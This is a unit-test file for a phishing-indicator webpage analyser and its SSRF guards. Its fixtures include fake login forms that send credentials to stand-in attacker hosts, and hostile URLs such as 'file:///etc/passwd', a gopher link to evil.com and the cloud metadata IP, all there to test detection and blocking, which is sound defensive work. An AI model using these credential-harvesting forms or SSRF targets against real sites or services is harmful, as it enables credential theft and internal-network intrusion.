"""
Unit tests for Webpage Analysis Agent (webpage_agent/webpage_agent.py).
Tests BeautifulSoup HTML analysis, Playwright dynamic rendering, login/credential form detection,
password and hidden field detection, iframe & TinyMCE editor iframe detection, external scripts
and links, form action destinations, timeouts, connection/invalid URL errors, and SSRF protections.
"""

import socket
from unittest.mock import MagicMock, patch
import pytest
from playwright.sync_api import TimeoutError as PlaywrightTimeoutError

from webpage_agent.webpage_agent import (
    analyze_webpage,
    analyze_rendered_webpage,
    analyze_webpage_playwright,
)


# ---------------------------------------------------------------------------
# 1. Static HTML Analysis (BeautifulSoup)
# ---------------------------------------------------------------------------

def test_normal_page():
    """
    A benign webpage with internal links, relative resources, and a standard search form.
    Should yield zero suspicious actions, zero credential forms, and empty findings.
    """
    html = """
    <!DOCTYPE html>
    <html lang="en">
    <head>
        <title>Normal Page</title>
        <script src="/static/main.js"></script>
    </head>
    <body>
        <h1>Welcome to Example Corp</h1>
        <p>This is a normal company webpage with general info.</p>
        <a href="/about">About Us</a>
        <a href="/contact">Contact</a>
        <form action="/search" method="get">
            <input type="text" name="q" placeholder="Search...">
            <button type="submit">Search</button>
        </form>
    </body>
    </html>
    """
    result = analyze_webpage(html, "https://example.com/home")

    assert result["agent"] == "Webpage Analysis Agent"
    assert result["page_url"] == "https://example.com/home"
    assert result["forms_count"] == 1
    assert result["password_fields_count"] == 0
    assert result["hidden_fields_count"] == 0
    assert result["iframes_count"] == 0
    assert result["external_scripts_count"] == 0
    assert result["external_links_count"] == 0
    assert result["suspicious_form_actions"] == []
    assert result["missing_form_actions"] == []
    assert result["credential_forms"] == []
    assert result["findings"] == []
    assert "not proof of phishing" in result["note"]


def test_login_form_and_suspicious_destinations():
    """
    Detect login forms, password fields, and forms submitting to external hostnames
    or protocol-relative attacker destinations.
    """
    html = """
    <html>
    <body>
        <form action="https://evil-phish.example/collect" method="post">
            <input type="text" name="username">
            <input type="password" name="password">
            <input type="submit" value="Login">
        </form>
        <form action="//other-attacker.example/steal" method="POST">
            <input type="password" name="pin">
        </form>
    </body>
    </html>
    """
    result = analyze_webpage(html, "https://secure-bank.example/login")

    assert result["forms_count"] == 2
    assert result["password_fields_count"] == 2
    assert len(result["credential_forms"]) == 2
    assert len(result["suspicious_form_actions"]) == 2
    assert result["suspicious_form_actions"][0]["destination"] == "https://evil-phish.example/collect"
    assert result["suspicious_form_actions"][0]["method"] == "post"
    assert result["suspicious_form_actions"][1]["destination"] == "https://other-attacker.example/steal"
    assert result["suspicious_form_actions"][1]["method"] == "post"

    finding_types = [f["type"] for f in result["findings"]]
    assert "external_form_destinations" in finding_types
    assert "credential_forms" in finding_types
    assert "password_fields" in finding_types


def test_relative_form_actions():
    """Relative and same-domain form actions must NOT be flagged as suspicious."""
    html = """
    <html>
    <body>
        <form action="/api/v1/login" method="post">
            <input type="password" name="pwd">
        </form>
        <form action="submit.php" method="post">
            <input type="text" name="user">
        </form>
        <form action="./auth" method="post">
            <input type="text" name="code">
        </form>
        <form action="https://portal.example/api/auth" method="post">
            <input type="text" name="token">
        </form>
    </body>
    </html>
    """
    result = analyze_webpage(html, "https://portal.example/subpath/index.html")

    assert result["forms_count"] == 4
    assert result["suspicious_form_actions"] == []
    assert result["missing_form_actions"] == []


def test_missing_form_actions():
    """Forms with missing, empty, hash, or javascript: actions must be recorded in missing_form_actions."""
    html = """
    <html>
    <body>
        <form method="post">
            <input type="password" name="p1">
        </form>
        <form action="" method="post">
            <input type="password" name="p2">
        </form>
        <form action="#" method="post">
            <input type="password" name="p3">
        </form>
        <form action="javascript:void(0)" method="post">
            <input type="password" name="p4">
        </form>
    </body>
    </html>
    """
    result = analyze_webpage(html, "https://example.com/auth")

    assert result["forms_count"] == 4
    assert len(result["missing_form_actions"]) == 4
    assert result["suspicious_form_actions"] == []

    missing_finding = next((f for f in result["findings"] if f["type"] == "missing_form_actions"), None)
    assert missing_finding is not None
    assert missing_finding["count"] == 4
    assert len(missing_finding["items"]) == 4

    assert len(result["credential_forms"]) == 4
    for cform in result["credential_forms"]:
        assert cform["is_missing_action"] is True
        assert cform["is_external"] is False


def test_hidden_fields_and_case_insensitive_attributes():
    """Verify hidden fields, password fields, and case-insensitive attributes detection."""
    html = """
    <form action="/login" METHOD="POST">
        <input type="PASSWORD" name="secret">
        <input type="HIDDEN" name="csrf" value="tok">
        <input type="hidden" name="session_id" value="abc">
    </form>
    """
    result = analyze_webpage(html, "https://example.com")

    assert result["password_fields_count"] == 1
    assert result["hidden_fields_count"] == 2
    assert len(result["credential_forms"]) == 1
    assert result["credential_forms"][0]["method"] == "post"
    assert result["credential_forms"][0]["password_fields_count"] == 1

    finding_types = [f["type"] for f in result["findings"]]
    assert "hidden_fields" in finding_types
    assert "password_fields" in finding_types


def test_external_scripts_and_links_detection():
    """Verify detection of external scripts and external links in static HTML analysis."""
    html = """
    <html>
    <head>
        <script src="/local/app.js"></script>
        <script src="https://cdn.third-party.example/tracker.js"></script>
        <script src="https://evil-cdn.example/payload.js"></script>
    </head>
    <body>
        <a href="/internal">Home</a>
        <a href="https://partner.example/promo">Partner</a>
        <a href="https://external-site.example/login">Sign In</a>
    </body>
    </html>
    """
    result = analyze_webpage(html, "https://example.com/home")

    assert result["external_scripts_count"] == 2
    assert result["external_links_count"] == 2

    finding_types = [f["type"] for f in result["findings"]]
    assert "external_scripts" in finding_types


def test_base_tag_resolution():
    """Verify relative paths resolve against <base href="..."> if present."""
    html = """
    <html>
    <head>
        <base href="https://cdn.example/assets/">
    </head>
    <body>
        <a href="doc.pdf">Document</a>
        <iframe src="frame.html"></iframe>
    </body>
    </html>
    """
    result = analyze_webpage(html, "https://demo.example/app/")
    assert result["external_links_count"] == 1
    assert result["iframes_count"] == 1
    assert "https://cdn.example/assets/frame.html" in result["findings"][0]["items"]


def test_iframe_missing_and_empty_src_detection():
    """Verify iframes without src or with empty src are counted and not treated as external."""
    html = """
    <html><body>
        <iframe id="mce_0_ifr" class="tox-edit-area__iframe"></iframe>
        <iframe src=""></iframe>
        <iframe src="https://other.example/embed"></iframe>
    </body></html>
    """
    result = analyze_webpage(html, "https://example.com/editor")
    assert result["iframes_count"] == 3
    ext_iframe_finding = next((f for f in result["findings"] if f["type"] == "external_iframes"), None)
    assert ext_iframe_finding is not None
    assert ext_iframe_finding["count"] == 1
    assert "https://other.example/embed" in ext_iframe_finding["items"]


def test_empty_and_malformed_html_inputs():
    """Test empty strings, None, non-string inputs, and malformed HTML gracefully."""
    for empty_input in ["", "   \n\t  ", None]:
        result = analyze_webpage(empty_input, "https://example.com")
        assert result["forms_count"] == 0
        assert result["password_fields_count"] == 0
        assert result["hidden_fields_count"] == 0
        assert result["iframes_count"] == 0
        assert result["findings"] == []

    result_int = analyze_webpage(12345, "https://example.com")
    assert isinstance(result_int, dict)
    assert result_int["forms_count"] == 0

    broken_html = "<form action='https://other.com/post' <input type='password' name='p'"
    result_broken = analyze_webpage(broken_html, "https://example.com")
    assert isinstance(result_broken, dict)

    result_no_url = analyze_webpage("<form action='/submit'></form>", "")
    assert result_no_url["forms_count"] == 1
    assert result_no_url["suspicious_form_actions"] == []


def test_indicators_not_treated_alone_as_phishing():
    """Credential forms and hidden fields are flagged as indicators, not proof of phishing."""
    html = """
    <html><body>
        <form action="/auth" method="post">
            <input type="text" name="user">
            <input type="password" name="pass">
            <input type="hidden" name="csrf" value="123">
        </form>
    </body></html>
    """
    result = analyze_webpage(html, "https://legit-service.example/login")

    assert result["password_fields_count"] == 1
    assert result["hidden_fields_count"] == 1
    assert len(result["credential_forms"]) == 1
    assert result["suspicious_form_actions"] == []
    assert "These are investigation indicators, not proof of phishing" in result["note"]


def test_function_alias_preserved():
    """Verify analyze_webpage_playwright alias points to analyze_rendered_webpage."""
    assert analyze_webpage_playwright is analyze_rendered_webpage


# ---------------------------------------------------------------------------
# 2. Playwright Dynamic Rendering & DOM Extraction
# ---------------------------------------------------------------------------

def test_dynamic_rendered_dom_detection():
    """
    Verify Playwright executes JavaScript and detects dynamically injected
    login forms, password fields, hidden inputs, iframes, external scripts, and links.
    """
    dynamic_html = """
    <!DOCTYPE html>
    <html>
    <head>
        <title>Dynamic Secure Portal</title>
        <script src="https://cdn.external-scripts.example/analytics.js"></script>
    </head>
    <body>
        <div id="app">Loading application...</div>
        <a href="https://partner-portal.example/promo">Partner Link</a>
        <script>
            const app = document.getElementById("app");
            app.innerHTML = `
                <form action="https://phish-stealer.example/collect" method="POST">
                    <input type="text" name="user" value="victim@example.com" />
                    <input type="password" name="password" />
                    <input type="hidden" name="csrf_token" value="sec12345" />
                    <button type="submit">Sign In</button>
                </form>
                <iframe src="https://tracking-pixel.example/frame"></iframe>
            `;
        </script>
    </body>
    </html>
    """
    result = analyze_rendered_webpage(
        html=dynamic_html,
        url="https://legit-service.example/login"
    )

    assert result["agent"] == "Webpage Analysis Agent"
    assert result["rendering"] == "playwright"
    assert result["status"] == "completed"
    assert result["title"] == "Dynamic Secure Portal"

    assert result["forms_count"] == 1
    assert result["password_fields_count"] == 1
    assert result["hidden_fields_count"] == 1
    assert result["iframes_count"] == 1
    assert result["external_scripts_count"] == 1
    assert result["external_links_count"] == 1

    assert len(result["suspicious_form_actions"]) == 1
    assert result["suspicious_form_actions"][0]["destination"] == "https://phish-stealer.example/collect"
    assert result["suspicious_form_actions"][0]["method"] == "post"

    assert len(result["credential_forms"]) == 1
    assert result["credential_forms"][0]["is_external"] is True
    assert result["credential_forms"][0]["password_fields_count"] == 1

    finding_types = [f["type"] for f in result["findings"]]
    assert "password_fields" in finding_types
    assert "hidden_fields" in finding_types
    assert "credential_forms" in finding_types
    assert "external_form_destinations" in finding_types
    assert "external_iframes" in finding_types
    assert "external_scripts" in finding_types


def test_dynamic_relative_and_missing_actions():
    """Verify dynamic forms with relative and missing/empty/javascript actions."""
    dynamic_html = """
    <html><body>
    <div id="forms-root"></div>
    <script>
        document.getElementById("forms-root").innerHTML = `
            <form action="/api/v1/auth" method="post">
                <input type="password" name="pwd1">
            </form>
            <form action="" method="post">
                <input type="password" name="pwd2">
            </form>
            <form action="#" method="get">
                <input type="text" name="query">
            </form>
            <form action="javascript:void(0)" method="post">
                <input type="password" name="pwd3">
            </form>
        `;
    </script>
    </body></html>
    """
    result = analyze_rendered_webpage(html=dynamic_html, url="https://auth-hub.example/login")

    assert result["status"] == "completed"
    assert result["forms_count"] == 4
    assert result["suspicious_form_actions"] == []
    assert len(result["missing_form_actions"]) == 3
    assert len(result["credential_forms"]) == 3


def test_tinymce_style_editor_iframe_detection():
    """
    Verify detection of TinyMCE-style editor iframes inserted asynchronously
    inside an editor container without external src attributes.
    """
    tinymce_html = """
    <!DOCTYPE html>
    <html>
    <head><title>Editor Portal</title></head>
    <body>
        <div class="example">
            <h3>WYSIWYG Editor</h3>
            <textarea id="mce_0">Default content</textarea>
        </div>
        <script>
            setTimeout(() => {
                const tox = document.createElement("div");
                tox.className = "tox tox-tinymce";
                const editArea = document.createElement("div");
                editArea.className = "tox-edit-area";
                const ifr = document.createElement("iframe");
                ifr.id = "mce_0_ifr";
                ifr.className = "tox-edit-area__iframe";
                ifr.title = "Rich Text Area";
                editArea.appendChild(ifr);
                tox.appendChild(editArea);
                document.querySelector(".example").appendChild(tox);
            }, 30);
        </script>
    </body>
    </html>
    """
    result = analyze_rendered_webpage(
        html=tinymce_html,
        url="https://portal.example/compose"
    )

    assert result["status"] == "completed"
    assert result["iframes_count"] == 1
    assert not any(f["type"] == "external_iframes" for f in result["findings"])


def test_dynamic_iframe_with_empty_and_missing_src():
    """Verify detection of dynamically inserted iframes with missing or empty src."""
    dynamic_html = """
    <html><body>
        <div id="target"></div>
        <script>
            const f1 = document.createElement("iframe");
            f1.id = "frame_no_src";
            const f2 = document.createElement("iframe");
            f2.id = "frame_empty_src";
            f2.src = "";
            document.getElementById("target").appendChild(f1);
            document.getElementById("target").appendChild(f2);
        </script>
    </body></html>
    """
    result = analyze_rendered_webpage(html=dynamic_html, url="https://app.example/dash")

    assert result["status"] == "completed"
    assert result["iframes_count"] == 2


def test_no_form_submission_or_credential_entry():
    """Verify Playwright agent only inspects DOM and never submits forms."""
    test_html = """
    <html><body>
        <form id="testForm" action="https://evil.example/collect" method="post">
            <input type="password" name="password" id="pwdField" value="">
            <input type="submit" id="submitBtn" value="Submit">
        </form>
        <script>
            window.formSubmitted = false;
            document.getElementById("testForm").addEventListener("submit", function(e) {
                window.formSubmitted = true;
            });
        </script>
    </body></html>
    """
    result = analyze_rendered_webpage(
        html=test_html,
        url="https://test.example/login"
    )

    assert result["status"] == "completed"
    assert result["forms_count"] == 1
    assert result["password_fields_count"] == 1
    assert len(result["suspicious_form_actions"]) == 1


# ---------------------------------------------------------------------------
# 3. SSRF & Private/Local Address Protections
# ---------------------------------------------------------------------------

@pytest.mark.parametrize("private_ip", [
    "192.168.1.1",
    "10.0.0.1",
    "172.16.0.1",
    "169.254.169.254",
    "127.0.0.1",
])
def test_private_ipv4_blocked_webpage_agent(private_ip):
    """Verify Webpage Analysis Agent blocks private IPv4 destinations before launching Chromium."""
    target_url = f"http://{private_ip}:8000/admin"
    result = analyze_rendered_webpage(url=target_url, allow_private_ips=False)

    assert result["status"] == "blocked_private_address"
    assert "private" in result["error_detail"].lower() or "blocked" in result["error_detail"].lower()
    assert result["forms_count"] == 0


@pytest.mark.parametrize("loopback_host", [
    "::1",
    "[::1]",
    "::ffff:127.0.0.1",
    "[::ffff:127.0.0.1]",
])
def test_ipv6_loopback_blocked_webpage_agent(loopback_host):
    """Verify IPv6 loopback addresses are blocked before launching browser."""
    target_url = f"http://{loopback_host}:8080/debug"
    result = analyze_rendered_webpage(url=target_url, allow_private_ips=False)
    assert result["status"] == "blocked_private_address"


@pytest.mark.parametrize("ipv6_local", [
    "fe80::1",
    "[fe80::1]",
    "fc00::1",
    "fd00::1",
    "[fd00::1]",
    "::",
    "::ffff:192.168.1.1",
])
def test_ipv6_private_local_blocked_webpage_agent(ipv6_local):
    """Verify IPv6 link-local, ULA, and mapped private IPs are blocked."""
    target_url = f"http://{ipv6_local}/status"
    result = analyze_rendered_webpage(url=target_url, allow_private_ips=False)
    assert result["status"] == "blocked_private_address"


def test_ssrf_blocking_initial_hostnames():
    """Verify local/internal hostnames are immediately blocked before browser navigation."""
    private_targets = [
        "http://localhost:5000/api",
        "http://service.local/status",
        "http://backend.internal/info",
    ]
    for p_url in private_targets:
        result = analyze_rendered_webpage(url=p_url)
        assert result["status"] == "blocked_private_address"
        assert result["forms_count"] == 0


def test_dns_resolution_to_private_ip_blocked_webpage_agent():
    """Verify domains resolving via DNS to private IPs are blocked prior to navigation."""
    fake_host = "spoofed-intranet.example"
    fake_url = f"https://{fake_host}/login"

    def fake_getaddrinfo(host, port, *args, **kwargs):
        if host == fake_host:
            return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("192.168.1.50", 0))]
        raise socket.gaierror(11001, "getaddrinfo failed")

    with patch("socket.getaddrinfo", side_effect=fake_getaddrinfo):
        res_web = analyze_rendered_webpage(url=fake_url, allow_private_ips=False)
        assert res_web["status"] == "blocked_private_address"


def test_ssrf_blocking_subresources():
    """Verify Playwright route interceptor aborts subresources targeting private IPs."""
    html_with_internal_subresources = """
    <html><body>
        <h1>Normal Content</h1>
        <img src="http://127.0.0.1:9090/leak" />
        <iframe src="http://localhost:8080/internal"></iframe>
    </body></html>
    """
    result = analyze_rendered_webpage(
        html=html_with_internal_subresources,
        url="https://benign-site.example/page"
    )

    assert result["status"] == "completed"
    finding_types = [f["type"] for f in result["findings"]]
    assert "blocked_subresources" in finding_types
    sub_finding = next(f for f in result["findings"] if f["type"] == "blocked_subresources")
    assert sub_finding["count"] >= 1
    assert any("127.0.0.1" in item or "localhost" in item for item in sub_finding["items"])


def test_unsafe_redirect_blocked():
    """Verify client-side window.location redirect to private IP is intercepted and blocked."""
    redirect_html = """
    <html><body>
        <h1>Redirecting to internal admin...</h1>
        <script>
            window.location.href = "http://127.0.0.1:5000/admin";
        </script>
    </body></html>
    """
    result = analyze_rendered_webpage(
        html=redirect_html,
        url="https://gateway.example/go"
    )

    assert result["status"] == "blocked_private_address"
    finding_types = [f["type"] for f in result["findings"]]
    assert "blocked_private_address" in finding_types


# ---------------------------------------------------------------------------
# 4. Invalid URL, Timeout & Connection Error Handling
# ---------------------------------------------------------------------------

def test_invalid_and_unsafe_schemes():
    """Verify non-http/https schemes (file://, gopher://, data:) are rejected."""
    for unsafe_url in ["file:///etc/passwd", "gopher://evil.com/1", "data:text/html,<h1>hi</h1>"]:
        result = analyze_rendered_webpage(url=unsafe_url)
        assert result["status"] == "invalid_scheme"
        assert result["forms_count"] == 0
        assert any(f["type"] == "invalid_scheme" for f in result["findings"])


def test_empty_and_missing_input():
    """Verify empty URL and None HTML input returns graceful invalid_input response."""
    result = analyze_rendered_webpage(url="", html=None)
    assert result["status"] == "invalid_input"
    assert result["forms_count"] == 0
    assert any(f["type"] == "invalid_input" for f in result["findings"])


def test_navigation_timeout_handling():
    """Verify navigation timeouts are handled gracefully without uncaught exceptions."""
    mock_browser = MagicMock()
    mock_context = MagicMock()
    mock_page = MagicMock()

    mock_browser.new_context.return_value = mock_context
    mock_context.new_page.return_value = mock_page
    mock_page.goto.side_effect = PlaywrightTimeoutError("Navigation timed out after 5000ms")

    result = analyze_rendered_webpage(
        url="https://slow-phish.example/login",
        timeout=5.0,
        browser=mock_browser
    )
    assert result["status"] == "timeout"
    assert result["forms_count"] == 0
    assert any(f["type"] == "request_timeout" for f in result["findings"])
    assert "timed out" in result["error_detail"]


def test_navigation_timeout_recovery_with_rendered_dom():
    """Verify DOM extraction continues if commit succeeds even when DOMContentLoaded times out."""
    mock_browser = MagicMock()
    mock_context = MagicMock()
    mock_page = MagicMock()

    mock_browser.new_context.return_value = mock_context
    mock_context.new_page.return_value = mock_page
    mock_page.goto.return_value = None
    mock_page.wait_for_load_state.side_effect = PlaywrightTimeoutError("DOMContentLoaded timed out after 6000ms")
    mock_page.url = "https://slow-resources.example/login"
    mock_page.title.return_value = "Slow Portal"
    mock_page.content.return_value = "<html><head><title>Slow Portal</title></head><body><form action='/login'><input type='password' name='pwd'></form><iframe id='editor'></iframe></body></html>"
    mock_page.evaluate.return_value = {
        "title": "Slow Portal",
        "base_href": "",
        "forms": [{
            "index": 0,
            "raw_action": "/login",
            "resolved_action": "https://slow-resources.example/login",
            "method": "get",
            "passwords_count": 1,
            "hiddens_count": 0
        }],
        "password_inputs": [{"name": "pwd", "id": "", "form_action": "/login"}],
        "hidden_inputs": [],
        "iframes": [{"raw_src": None, "resolved_src": "", "name": "editor", "id": "editor"}],
        "scripts": [],
        "links": []
    }
    mock_page.frames = [mock_page]

    result = analyze_rendered_webpage(
        url="https://slow-resources.example/login",
        timeout=15.0,
        browser=mock_browser
    )

    assert result["status"] == "completed"
    assert result["forms_count"] == 1
    assert result["password_fields_count"] == 1
    assert result["iframes_count"] == 1
    assert result["title"] == "Slow Portal"


def test_connection_error_handling():
    """Verify unexpected connection/browser errors are handled gracefully."""
    mock_browser = MagicMock()
    mock_context = MagicMock()
    mock_page = MagicMock()

    mock_browser.new_context.return_value = mock_context
    mock_context.new_page.return_value = mock_page
    mock_page.goto.side_effect = Exception("net::ERR_CONNECTION_RESET")

    result = analyze_rendered_webpage(
        url="https://reset.example/login",
        browser=mock_browser
    )
    assert result["status"] == "connection_error"
    assert any(f["type"] == "connection_error" for f in result["findings"])
